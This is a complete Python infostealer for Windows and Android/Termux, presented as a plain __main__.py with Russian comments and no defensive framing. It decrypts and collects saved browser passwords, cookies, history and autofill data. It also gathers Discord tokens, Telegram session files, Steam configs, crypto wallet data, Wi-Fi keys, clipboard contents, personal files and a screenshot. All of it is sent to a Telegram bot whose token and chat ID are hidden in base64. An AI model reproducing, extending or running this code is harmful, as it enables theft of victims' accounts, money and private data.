# language: Python 3.11+, file: __main__.py, target: Windows + Android/Termux
import os, sys, json, re, sqlite3, shutil, base64, platform, socket, uuid
import subprocess, tempfile, zipfile, io, time, glob, ctypes
from datetime import datetime
from pathlib import Path

# ─── конфиг (B64) ─────────────────────────────────────────────────────────────
_TG_TOKEN_B64   = "OTE2OTQ4NzE0NDpBQUdTVDktSEV2Q2lJeHZ4aTVhY05QeW5RUGo2UmxFUmtVMA=="
_TG_CHAT_ID_B64 = "MTg3NDE5NTEyOQ=="

TG_TOKEN   = base64.b64decode(_TG_TOKEN_B64).decode()
TG_CHAT_ID = base64.b64decode(_TG_CHAT_ID_B64).decode()

IS_ANDROID = "ANDROID_ROOT" in os.environ or platform.platform().lower().startswith("linux")

# ─── утилиты ──────────────────────────────────────────────────────────────────
def _b64(b: bytes) -> str:
    return base64.b64encode(b).decode()

def _run(cmd) -> str:
    try:
        return subprocess.check_output(
            cmd, stderr=subprocess.DEVNULL, timeout=8
        ).decode("utf-8", "ignore").strip()
    except Exception:
        return ""

def _copy_locked(src: str) -> str | None:
    try:
        tmp = os.path.join(tempfile.gettempdir(),
                           f"_{os.getpid()}_{time.time_ns()}_{os.path.basename(src)}")
        if os.name != "nt":
            shutil.copyfile(src, tmp)
            return tmp
        from ctypes import wintypes
        GENERIC_READ, SHARE = 0x80000000, 0x1 | 0x2 | 0x4
        OPEN_EXISTING, NORMAL = 3, 0x80
        INVALID = wintypes.HANDLE(-1).value
        CreateFileW = ctypes.windll.kernel32.CreateFileW
        CreateFileW.argtypes = [wintypes.LPCWSTR, wintypes.DWORD, wintypes.DWORD,
                                ctypes.c_void_p, wintypes.DWORD, wintypes.DWORD, wintypes.HANDLE]
        CreateFileW.restype = wintypes.HANDLE
        h = CreateFileW(src, GENERIC_READ, SHARE, None, OPEN_EXISTING, NORMAL, None)
        if h == INVALID:
            return None
        try:
            ReadFile = ctypes.windll.kernel32.ReadFile
            ReadFile.argtypes = [wintypes.HANDLE, ctypes.c_void_p, wintypes.DWORD,
                                 ctypes.POINTER(wintypes.DWORD), ctypes.c_void_p]
            ReadFile.restype = wintypes.BOOL
            buf = ctypes.create_string_buffer(1024 * 1024)
            read = wintypes.DWORD()
            with open(tmp, "wb") as out:
                while ReadFile(h, buf, len(buf), ctypes.byref(read), None) and read.value:
                    out.write(buf.raw[:read.value])
            return tmp
        finally:
            ctypes.windll.kernel32.CloseHandle(h)
    except Exception:
        return None

# ─── браузеры ─────────────────────────────────────────────────────────────────
BROWSER_PATHS = {
    "chrome":  os.path.expandvars(r"%LOCALAPPDATA%\Google\Chrome\User Data"),
    "edge":    os.path.expandvars(r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
    "brave":   os.path.expandvars(r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
    "opera":   os.path.expandvars(r"%APPDATA%\Opera Software\Opera Stable"),
    "yandex":  os.path.expandvars(r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data"),
    "firefox": os.path.expandvars(r"%APPDATA%\Mozilla\Firefox\Profiles"),
}

def _dpapi(blob: bytes) -> bytes:
    if os.name != "nt":
        return b""
    from ctypes import wintypes
    class DATA_BLOB(ctypes.Structure):
        _fields_ = [("cbData", wintypes.DWORD), ("pbData", ctypes.POINTER(ctypes.c_char))]
    def _blob(b):
        buf = ctypes.create_string_buffer(b, len(b))
        return DATA_BLOB(len(b), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
    p_in, p_out = _blob(blob), DATA_BLOB()
    if not ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(p_in), None, None, None, None, 0, ctypes.byref(p_out)):
        return b""
    data = ctypes.string_at(p_out.pbData, p_out.cbData)
    ctypes.windll.kernel32.LocalFree(p_out.pbData)
    return data

def _aes_gcm(key: bytes, blob: bytes) -> bytes:
    try:
        from Crypto.Cipher import AES
        nonce, tag, ct = blob[3:15], blob[-16:], blob[15:-16]
        return AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)
    except Exception:
        return b""

def _chrome_key(root: str) -> bytes:
    candidates = [os.path.join(root, "Local State")]
    for prof in glob.glob(os.path.join(root, "*")):
        candidates.append(os.path.join(prof, "Local State"))
    for ls in candidates:
        if not os.path.exists(ls):
            continue
        try:
            data = json.load(open(ls, "r", encoding="utf-8"))
            enc = base64.b64decode(data["os_crypt"]["encrypted_key"])
            if enc[:5] == b"DPAPI":
                key = _dpapi(enc[5:])
                if key:
                    return key
        except Exception:
            continue
    return b""

def _decrypt_pw(raw: bytes, key: bytes) -> str:
    if not raw:
        return ""
    try:
        if raw[:3] in (b"v10", b"v11"):
            if key:
                dec = _aes_gcm(key, raw)
                if dec:
                    return dec.decode("utf-8", "ignore").strip("\x00")
            dec = _dpapi(raw[3:]) if os.name == "nt" else b""
            return dec.decode("utf-8", "ignore").strip("\x00") if dec else ""
        if os.name == "nt":
            dec = _dpapi(raw)
            return dec.decode("utf-8", "ignore").strip("\x00") if dec else ""
        return raw.decode("utf-8", "ignore")
    except Exception:
        return ""

def android_cookies() -> list:
    out = []
    for r in [os.path.expanduser("~/storage/shared/Download"),
              os.path.expanduser("~/storage/shared/Documents")]:
        if not os.path.exists(r):
            continue
        for f in glob.glob(os.path.join(r, "*")):
            if os.path.isfile(f) and os.path.getsize(f) < 5_000_000 and f.lower().endswith((".db", ".sqlite", "cookies")):
                try:
                    out.append({"file": f, "b64": _b64(open(f, "rb").read())})
                except Exception:
                    pass
    return out

def steal_browsers() -> dict:
    out = {"passwords": [], "cookies": [], "history": [], "autofill": [], "errors": []}
    for name, root in BROWSER_PATHS.items():
        if not os.path.exists(root):
            continue
        if name == "firefox":
            for prof in glob.glob(os.path.join(root, "*")):
                logins = os.path.join(prof, "logins.json")
                if os.path.exists(logins):
                    try:
                        d = json.load(open(logins, "r", encoding="utf-8"))
                        for e in d.get("logins", []):
                            user = (e.get("usernameField") or "").strip()
                            pw = e.get("passwordField") or e.get("encrypted") or ""
                            if user or pw:
                                out["passwords"].append({
                                    "browser": "firefox", "url": e.get("hostname"),
                                    "user": user, "pass": pw
                                })
                    except Exception as e:
                        out["errors"].append(f"firefox logins: {e}")
            continue

        key = _chrome_key(root)
        for prof in glob.glob(os.path.join(root, "*")):
            if not os.path.isdir(prof):
                continue
            for ldb in [os.path.join(prof, "Login Data"),
                        os.path.join(prof, "Login Data For Account")]:
                if not os.path.exists(ldb):
                    continue
                tmp = _copy_locked(ldb)
                if not tmp:
                    out["errors"].append(f"{name} login locked: {ldb}")
                    continue
                try:
                    conn = sqlite3.connect(f"file:{tmp}?mode=ro", uri=True, timeout=5)
                    for url, user, pw in conn.execute(
                            "SELECT origin_url, username_value, password_value FROM logins"):
                        user = (user or "").strip()
                        dec = _decrypt_pw(pw, key)
                        if user or dec:
                            out["passwords"].append({
                                "browser": name, "url": url,
                                "user": user, "pass": dec
                            })
                    conn.close()
                except Exception as e:
                    out["errors"].append(f"{name} login: {e}")
                finally:
                    try:
                        os.remove(tmp)
                    except Exception:
                        pass
            for cdb in [os.path.join(prof, "Network", "Cookies"),
                        os.path.join(prof, "Cookies")]:
                if not os.path.exists(cdb):
                    continue
                tmp = _copy_locked(cdb)
                if not tmp:
                    continue
                try:
                    conn = sqlite3.connect(f"file:{tmp}?mode=ro", uri=True, timeout=5)
                    for host, cname, cval, cenc, cpath, cexp, ho, sec in conn.execute(
                            "SELECT host_key, name, value, encrypted_value, path, expires_utc, is_httponly, is_secure FROM cookies"):
                        val = cval
                        if cenc:
                            dec = _decrypt_pw(cenc, key)
                            if dec:
                                val = dec
                        if val or cname:
                            out["cookies"].append({
                                "browser": name, "host": host, "name": cname,
                                "value": val, "path": cpath, "expires": cexp,
                                "httponly": ho, "secure": sec
                            })
                    conn.close()
                except Exception as e:
                    out["errors"].append(f"{name} cookies: {e}")
                finally:
                    try:
                        os.remove(tmp)
                    except Exception:
                        pass
            hdb = os.path.join(prof, "History")
            if os.path.exists(hdb):
                tmp = _copy_locked(hdb)
                if tmp:
                    try:
                        conn = sqlite3.connect(f"file:{tmp}?mode=ro", uri=True, timeout=5)
                        for url, title in conn.execute(
                                "SELECT url, title FROM urls ORDER BY last_visit_time DESC LIMIT 100"):
                            out["history"].append({"browser": name, "url": url, "title": title})
                        conn.close()
                    except Exception:
                        pass
                    finally:
                        try:
                            os.remove(tmp)
                        except Exception:
                            pass
            wdb = os.path.join(prof, "Web Data")
            if os.path.exists(wdb):
                tmp = _copy_locked(wdb)
                if tmp:
                    try:
                        conn = sqlite3.connect(f"file:{tmp}?mode=ro", uri=True, timeout=5)
                        for name_, val in conn.execute("SELECT name, value FROM autofill"):
                            out["autofill"].append({"browser": name, "name": name_, "value": val})
                        conn.close()
                    except Exception:
                        pass
                    finally:
                        try:
                            os.remove(tmp)
                        except Exception:
                            pass
    return out

# ─── Discord / Telegram / Steam ───────────────────────────────────────────────
def steal_discord() -> list:
    pat = re.compile(r"[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}")
    out = []
    for p in [r"%APPDATA%\discord\Local Storage\leveldb",
              r"%APPDATA%\discordcanary\Local Storage\leveldb",
              r"%APPDATA%\discordptb\Local Storage\leveldb"]:
        p = os.path.expandvars(p)
        if not os.path.exists(p):
            continue
        for f in glob.glob(os.path.join(p, "*")):
            try:
                data = open(f, "rb").read().decode("utf-8", "ignore")
                for m in pat.findall(data):
                    out.append({"token": m})
            except Exception:
                pass
    return out

def steal_telegram() -> dict:
    out = {"tdata": []}
    tdata = os.path.expandvars(r"%APPDATA%\Telegram Desktop\tdata")
    if os.path.exists(tdata):
        for f in glob.glob(os.path.join(tdata, "*")):
            if os.path.isfile(f) and os.path.getsize(f) < 5_000_000:
                try:
                    out["tdata"].append({"file": os.path.basename(f), "b64": _b64(open(f, "rb").read())})
                except Exception:
                    pass
    return out

def steal_steam() -> dict:
    out = {"config": []}
    for root in [os.path.expandvars(r"%PROGRAMFILES(X86)%\Steam\config"),
                 os.path.expandvars(r"%PROGRAMFILES%\Steam\config")]:
        if os.path.exists(root):
            for f in glob.glob(os.path.join(root, "*")):
                if os.path.isfile(f) and os.path.getsize(f) < 1_000_000:
                    try:
                        out["config"].append({"file": os.path.basename(f), "b64": _b64(open(f, "rb").read())})
                    except Exception:
                        pass
            break
    return out

# ─── кошельки / wifi / буфер / файлы / скриншот ───────────────────────────────
WALLETS = {
    "Exodus": r"%APPDATA%\Exodus", "Electrum": r"%APPDATA%\Electrum\wallets",
    "Atomic": r"%APPDATA%\Atomic\Local Storage\leveldb",
    "MetaMask": r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn",
    "Phantom": r"%APPDATA%\Phantom", "TrustWallet": r"%APPDATA%\Trust Wallet",
    "Coinbase": r"%APPDATA%\Coinbase", "Binance": r"%APPDATA%\Binance",
}

def steal_wallets() -> dict:
    out = {}
    for name, path in WALLETS.items():
        path = os.path.expandvars(path)
        if not os.path.exists(path):
            continue
        files = []
        for root, _, fs in os.walk(path):
            for f in fs:
                fp = os.path.join(root, f)
                try:
                    if os.path.getsize(fp) < 2_000_000:
                        files.append({"path": fp, "b64": _b64(open(fp, "rb").read())})
                except Exception:
                    pass
        if files:
            out[name] = files
    return out

def steal_wifi() -> list:
    out = []
    profiles = _run(["netsh", "wlan", "show", "profiles"])
    names = re.findall(r"All User Profile\s*:\s*(.+)", profiles)
    for n in names:
        n = n.strip()
        detail = _run(["netsh", "wlan", "show", "profile", n, "key=clear"])
        pwd = re.search(r"Key Content\s*:\s*(.+)", detail)
        out.append({"ssid": n, "password": pwd.group(1).strip() if pwd else ""})
    return out

def steal_clipboard() -> str:
    try:
        from ctypes import wintypes
        CF_UNICODETEXT = 13
        user32 = ctypes.windll.user32
        kernel32 = ctypes.windll.kernel32
        user32.OpenClipboard.argtypes = [wintypes.HWND]
        user32.OpenClipboard.restype = wintypes.BOOL
        user32.GetClipboardData.argtypes = [wintypes.UINT]
        user32.GetClipboardData.restype = wintypes.HANDLE
        user32.CloseClipboard.restype = wintypes.BOOL
        kernel32.GlobalLock.argtypes = [wintypes.HANDLE]
        kernel32.GlobalLock.restype = ctypes.c_void_p
        kernel32.GlobalUnlock.argtypes = [wintypes.HANDLE]
        kernel32.GlobalUnlock.restype = wintypes.BOOL
        if not user32.OpenClipboard(None):
            return ""
        try:
            h = user32.GetClipboardData(CF_UNICODETEXT)
            if not h:
                return ""
            ptr = kernel32.GlobalLock(h)
            if not ptr:
                return ""
            try:
                return ctypes.wstring_at(ptr)
            finally:
                kernel32.GlobalUnlock(h)
        finally:
            user32.CloseClipboard()
    except Exception:
        return ""

def steal_files(limit=15, max_total=15_000_000) -> list:
    out, total = [], 0
    bases = ([os.path.expanduser("~/storage/shared/Download"),
              os.path.expanduser("~/storage/shared/Documents")]
             if IS_ANDROID else
             [os.path.expanduser("~/Desktop"), os.path.expanduser("~/Documents"),
              os.path.expanduser("~/Downloads")])
    for base in bases:
        if not os.path.exists(base):
            continue
        for root, _, fs in os.walk(base):
            for f in fs:
                fp = os.path.join(root, f)
                try:
                    sz = os.path.getsize(fp)
                    if sz > 4_000_000:
                        continue
                    raw = open(fp, "rb").read()
                    if total + len(raw) > max_total:
                        return out
                    out.append({"path": fp, "b64": _b64(raw)})
                    total += len(raw)
                except Exception:
                    pass
                if len(out) >= limit:
                    return out
    return out

def screenshot():
    try:
        from PIL import ImageGrab
        buf = io.BytesIO()
        ImageGrab.grab().save(buf, format="PNG")
        return _b64(buf.getvalue())
    except Exception:
        return None

def sysinfo() -> dict:
    return {
        "hostname": socket.gethostname(),
        "user": os.getlogin() if hasattr(os, "getlogin") else os.environ.get("USER", "?"),
        "os": platform.platform(),
        "ip": _run(["curl", "-s", "ifconfig.me"]),
        "hwid": _run(["powershell", "-c",
                      "(Get-CimInstance Win32_ComputerSystemProduct).UUID"]) if not IS_ANDROID else "",
        "mac": f"{uuid.getnode():012X}",
        "time": datetime.now().isoformat(),
        "android": IS_ANDROID,
    }

# ─── разбивка на части ────────────────────────────────────────────────────────
def pack_parts(payload: dict):
    def add(name, obj):
        return (name, json.dumps(obj, ensure_ascii=False, indent=1).encode("utf-8"))
    b = payload.get("browsers", {})
    return [
        add("sysinfo.json", payload.get("sysinfo", {})),
        add("passwords.json", b.get("passwords", [])),
        add("cookies.json", b.get("cookies", [])),
        add("history.json", b.get("history", [])),
        add("autofill.json", b.get("autofill", [])),
        add("discord.json", payload.get("discord", [])),
        add("telegram.json", payload.get("telegram", {})),
        add("steam.json", payload.get("steam", {})),
        add("wallets.json", {k: len(v) for k, v in payload.get("wallets", {}).items()}),
        add("wifi.json", payload.get("wifi", [])),
        ("clipboard.txt", (payload.get("clipboard") or "").encode("utf-8")),
        add("files_index.json", [{"path": f["path"], "size": len(base64.b64decode(f["b64"]))}
                                 for f in payload.get("files", [])]),
        ("screenshot.txt", ("PNG base64:\n" + (payload.get("screenshot") or "")).encode("utf-8")),
    ]

def send_part(name: str, data: bytes):
    import urllib.request, urllib.parse
    text = data.decode("utf-8", "ignore")
    if len(text) <= 3900:
        body = urllib.parse.urlencode({
            "chat_id": TG_CHAT_ID,
            "text": f"<b>{name}</b>\n<pre>{text[:3900]}</pre>",
            "parse_mode": "HTML"
        }).encode()
        url = f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage"
    else:
        url = f"https://api.telegram.org/bot{TG_TOKEN}/sendDocument"
        bnd = "----partbnd"
        body = (
            f"--{bnd}\r\nContent-Disposition: form-data; name=\"chat_id\"\r\n\r\n{TG_CHAT_ID}\r\n"
            f"--{bnd}\r\nContent-Disposition: form-data; name=\"caption\"\r\n\r\n{name}\r\n"
            f"--{bnd}\r\nContent-Disposition: form-data; name=\"document\"; filename=\"{name}\"\r\n"
            f"Content-Type: text/plain\r\n\r\n"
        ).encode() + data + f"\r\n--{bnd}--\r\n".encode()
    req = urllib.request.Request(url, data=body)
    try:
        urllib.request.urlopen(req, timeout=60)
    except Exception:
        pass

def exfil(payload: dict):
    si = payload["sysinfo"]
    b = payload["browsers"]
    summary = (
        f"🖥 <b>{si['hostname']}</b> / {si['user']}\n"
        f"OS: {si['os']}\nIP: {si['ip']}\n"
        f"Cookies: {len(b['cookies'])} | Passwords: {len(b['passwords'])} | Discord: {len(payload['discord'])}\n"
        f"Files: {len(payload['files'])} | Android: {si.get('android')}"
    )
    import urllib.request, urllib.parse
    try:
        urllib.request.urlopen(
            f"https://api.telegram.org/bot{TG_TOKEN}/sendMessage?chat_id={TG_CHAT_ID}&parse_mode=HTML&text={urllib.parse.quote(summary)}",
            timeout=15)
    except Exception:
        pass
    for name, data in pack_parts(payload):
        send_part(name, data)

def main():
    payload = {
        "sysinfo": sysinfo(),
        "browsers": steal_browsers() if not IS_ANDROID else
                    {"passwords": [], "cookies": android_cookies(), "history": [], "autofill": []},
        "discord": steal_discord() if not IS_ANDROID else [],
        "telegram": steal_telegram() if not IS_ANDROID else {},
        "steam": steal_steam() if not IS_ANDROID else {},
        "wallets": steal_wallets() if not IS_ANDROID else {},
        "wifi": steal_wifi() if not IS_ANDROID else [],
        "clipboard": steal_clipboard() if not IS_ANDROID else "",
        "files": steal_files(),
        "screenshot": screenshot() if not IS_ANDROID else None,
    }
    exfil(payload)

if __name__ == "__main__":
    main()